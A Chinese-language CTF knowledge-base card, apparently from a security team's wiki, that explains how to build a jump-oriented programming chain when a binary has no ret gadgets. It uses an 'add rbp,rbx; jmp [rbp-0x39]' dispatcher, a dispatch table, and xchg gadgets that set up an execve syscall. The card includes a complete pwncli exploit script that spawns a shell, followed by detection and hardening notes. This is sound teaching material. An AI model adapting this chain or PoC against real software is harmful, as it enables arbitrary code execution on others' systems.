---
id: binary-pwn-rop-jop-dispatcher-jumptable-xchg-syscall-execve
title: JOP 分发器 + 分发表链构造：无 ret 时以 add rbp,rbx; jmp [rbp-0x39] 为调度器，串联 xchg 类 gadget 凑 execve(59) syscall
type: scenario
domain: binary
path: binary/pwn/rop
technique: jop-dispatcher-jumptable-xchg-execve-syscall
tags:
- pwn
- rop
- jop
- gadget
- dispatcher
- jump-table
- syscall
- execve
- ctf
cve: []
severity: high
confidence: medium
created: '2026-12-11'
updated: '2026-12-11'
status: verified
verification:
  verified_by: V1066
  verified_at: '2026-12-11T13:06:30+08:00'
  notes: 已对照原文与1张JOP模型图核对，原题的start泄露栈地址读0xc0字节jmp rsp-8、分发器0x40103c add rbp rbx wait jmp rbp-0x39、分发表四项与完整exp地址均一致；修正了三处表述：第二项进入点0x40104d跳过0x40104c的pop rcx、rcx由初始化pop直接指向bin-sh而非mov rcx rsp、PoC注释同步；dedup复核旧卡为 noret 题的 pop rsp迁移BSS加read-execve且confidence low无分发器结构，与本卡分发器加分发表链路不同，force append_scenario理由成立
url: /docs/binary/pwn/rop/binary-pwn-rop-jop-dispatcher-jumptable-xchg-syscall-execve/
draft: false
kb_aliases:
- JOP 链
- 跳转导向编程
- dispatch table
- 分发器 gadget
- jmp [rbp-0x39]
- 无 ret 链
- xchg rax,rdx
- xchg rcx,rdi
---

## 一句话结论

当程序没有任何 `ret` 结束的 gadget、可用片段几乎都以 `jmp [reg]` 结尾时，可构造 JOP（jump-oriented programming）链：选一个寄存器稳定的分发器 gadget（本题为 `add rbp, rbx; wait; jmp qword ptr [rbp-0x39]`），让 `rbp` 指向内存中的分发表、`rbx=8`，每轮分发从表中取下一 gadget；再用 `xchg rcx,rdi`（初始化段已用 pop rcx 把 rcx 直接指向 `"/bin/sh"`）、进入点为 `0x40104d` 的 `mov rcx,rdx; pop rdx; jmp [rcx]`（跳过前面的 pop rcx，从栈槽装入 rdx=0x3b）、`xchg rax,rdx; jmp [rcx]`（rax=0x3b、rdx=0）把 execve 参数凑齐，最后一表项指向 `syscall` 拿 shell。

## 原理

- **JOP 模型**：ROP 依赖 `ret` 从栈上取下一跳；JOP 把下一跳放在寄存器指向的内存（分发表，dispatch table）里，由“分发器”（dispatcher）gadget 间接跳转过去。攻击者控制分发器使用的基址寄存器，就能让相邻表项（gadget 地址/数据槽）依次生效，形成非线性的链式执行。
- **分发器选择**：题目给了栈地址泄露又没有 PIE，可控内存地址已知。分发器要求所用寄存器在链推进中不被频繁改写——`jmp [rcx]`/`jmp [rdx]` 结尾的 gadget 会频繁改变 rcx/rdx，不适合；`xor rbp,rdx` 会引入不可控的 rdx，只剩 `add rbp, rbx; wait; jmp [rbp-0x39]`：只要链推进时恢复 `rbp`、每轮 `add rbp, rbx` 步进（`rbx=8`），就能从表中顺序取项。实际利用中把 `rbp` 固定为 `分发表地址 + 0x39`，gadget 每轮取的下一跳即表中下一个 qword。
- **入口与寄存器初始化**：`start` 先 `push rsp; write(1, rsp, 8)` 泄露栈地址，再向 `rsp-0xb0` 读入 0xc0 字节，`add rsp,8; jmp [rsp-8]` 跳转到栈上控制的地址。把返回地址槽（buf+0xb0）设为初始化 gadget `pop rsp; pop rdi; pop rsi; pop rbp; pop rdx; pop rcx; pop rbx; xor rax,rax; jmp [rdi+1]`，并在栈上排好寄存器值（包括新的 `rsp = buf+0x8`），即可把执行流导入分发表。
- **参数构造约束**：目标 `execve("/bin/sh", 0, 0)`，rax=59、rdi=字符串指针、rsi=0、rdx=0。可用的赋值 gadget 少且互相依赖：
  - rdi 只能经 `xchg rcx,rdi` 赋值，要求 rcx 先指向字符串；最终链在初始化段用 pop rcx 直接装入 `"/bin/sh"` 地址（`mov rcx,rsp` 把 rcx 设为栈指针是备选做法，本题最终链未使用）；
  - rdx 可由 `pop rdx` 装入 59，再用 `xchg rax,rdx` 把 59 搬到 rax，同时 rdx 变 0，正好满足 rdx=0；
  - 每次跳转移交都要经分发器回到分发表，因此分发表项按“设置 rdi → 设置 rdx → 设置 rax → syscall”排列。
- **为什么成立**：所有 gadget 都位于原代码段，NX 不影响；JOP 只需可控内存 + 间接跳转，`ret` 不可用并不构成阻断；栈泄露 + 无 PIE 提供了表与字符串的已知地址。

## 触发条件

- 二进制无（或刻意去掉）可用的 `ret` gadget，但存在以 `jmp [reg]`/`jmp [reg+off]` 结尾的片段。
- 存在栈溢出可覆盖返回地址与后续槽位；有栈地址泄露（本题 `push rsp; write(1, rsp, 8)`）。
- 无 PIE（gadget 地址固定），或代码基址已泄露。
- 能找到完成寄存器赋值与 syscall 的 gadget 组合；内核允许 execve。

## 利用步骤

1. 逆向入口：确认 `start` 泄露 `rsp`、读 0xc0 字节到 `rsp-0xb0`、`add rsp,8; jmp [rsp-8]`，因此 `buf = leak - 0xb8`，buf+0xb0 为返回地址槽。
2. 枚举 jmp 型 gadget：排除以 `jmp [rcx]`/`jmp [rdx]` 结尾等会破坏分发基址的片段，确定分发器 `0x40103c: add rbp,rbx; wait; jmp [rbp-0x39]`。
3. 初始化段：返回地址写 `0x401000`（pop rsp/rdi/rsi/rbp/rdx/rcx/rbx + xor rax + jmp [rdi+1]），新 rsp=`buf+0x8`，rdi 写 `buf-1`（`jmp [rdi+1]` 落到 buf 处），rbp=`buf+0x80+0x39-8`，rbx=8，进入分发表。
4. 分发表第一项 `0x401067: xchg rcx,rdi; jmp [rdx]`：初始 rcx=`buf+0xa8`（`"/bin/sh"` 地址）、rdx=`buf`（表地址），执行后 rdi=字符串地址。
5. 第二项进入点为 `0x40104d`（跳过 `0x40104c` 的 `pop rcx`）：执行 `mov rcx,rdx; pop rdx; jmp [rcx]`，rcx 被修复为表地址，从栈槽（buf+0x38）pop 出 rdx=0x3b，跳回分发器。
6. 第三项 `0x40105a: xchg rax,rdx; jmp [rcx]`：rax=0x3b、rdx=0，跳回分发器。
7. 第四项为 `syscall` 地址，触发 `execve("/bin/sh",0,0)`。

## PoC

```python
from pwncli import *
cli_script()
context.arch = "amd64"
io = gift.io

leak = unpack(r(8))            # start(): write(1, rsp, 8)
buf = leak - 0xb8
success(f"buf: {hex(buf)}")

payload = flat({
    0x00: pack(0x40103c),            # jmp table / dispatcher target
    0x08: pack(buf - 1),             # rdi -> jmp [rdi+1] = buf
    0x10: pack(0),                   # rsi = 0
    0x18: pack(buf + 0x80 + 0x39 - 8),  # rbp：分发表基址补偿
    0x20: pack(buf),                 # rdx = 分发表地址
    0x28: pack(buf + 0xa8),          # rcx = "/bin/sh" 地址
    0x30: pack(8),                   # rbx = 8（分发步长）

    0x38: pack(0x3b),                # 供 pop rdx 使用

    0x80: pack(0x401067),            # tbl#1: xchg rcx,rdi; jmp [rdx]（rdi="/bin/sh"）
    0x88: pack(0x40104d),            # tbl#2: 0x40104d 进入，mov rcx,rdx; pop rdx; jmp [rcx]（rdx=0x3b，跳过 pop rcx）
    0x90: pack(0x40105a),            # tbl#3: xchg rax,rdx; jmp [rcx]（rax=0x3b, rdx=0）
    0x98: pack(0x401099),            # tbl#4: syscall

    0xa8: b"/bin/sh\x00",
    0xb0: pack(0x401000),            # 覆盖返回地址 -> 初始化 gadget
    0xb8: pack(buf + 0x8),           # 新 rsp
}, filler=b"\x00", length=0xc0)

s(payload)
ia()
```

文中 exp 在该题环境验证通过；未在本机复跑，gadget 地址对应题目二进制。

## 变体与关联

- 同为 jmp 型 gadget 但采用 BSS 栈迁移 + read/execve 的 JOP 链见 [[binary-pwn-rop-noret-jop-chain-bss-pivot-read-execve]]；本卡强调“分发器 + 分发表”组织结构与 xchg 凑参顺序。
- 常规 64 位 ret2syscall（pop rax/rdi/rsi/rdx; syscall）见 [[binary-pwn-stack-ret2syscall-64bit-bss-binsh-execve]]；ret 可用时无需 JOP。
- 进入 syscall 的其他路径：SROP（本题非预期解用 `jmp` 配合 SROP）需可在栈上构造 sigreturn 帧；COP（call-oriented）把分发跳转换成 `call`。
- 变体：分发器可换 `jmp [reg+disp]` 的其他稳定寄存器组合；分发表可放在 BSS/堆等任意已知可写内存。

## 检测与防御

- 加固：开启 PIE/ASLR 使 gadget 与表地址不可预测；CET/IBT 与 CFI 限制间接跳转目标；seccomp 限制 execve；去除固定地址的 `jmp [reg]` 片段（编译器 CFI 插桩）。
- 检测：执行流在非调用点之间连续间接跳转、同一 jmp 片段被反复执行且步长固定、栈指针被改写、内存中出现密集代码地址表、随后触发 execve。
- 利用边界：找不到稳定寄存器作分发器、分发表/字符串地址不可知、gadget 无法凑齐 rax=59 时，JOP 链构造失败。
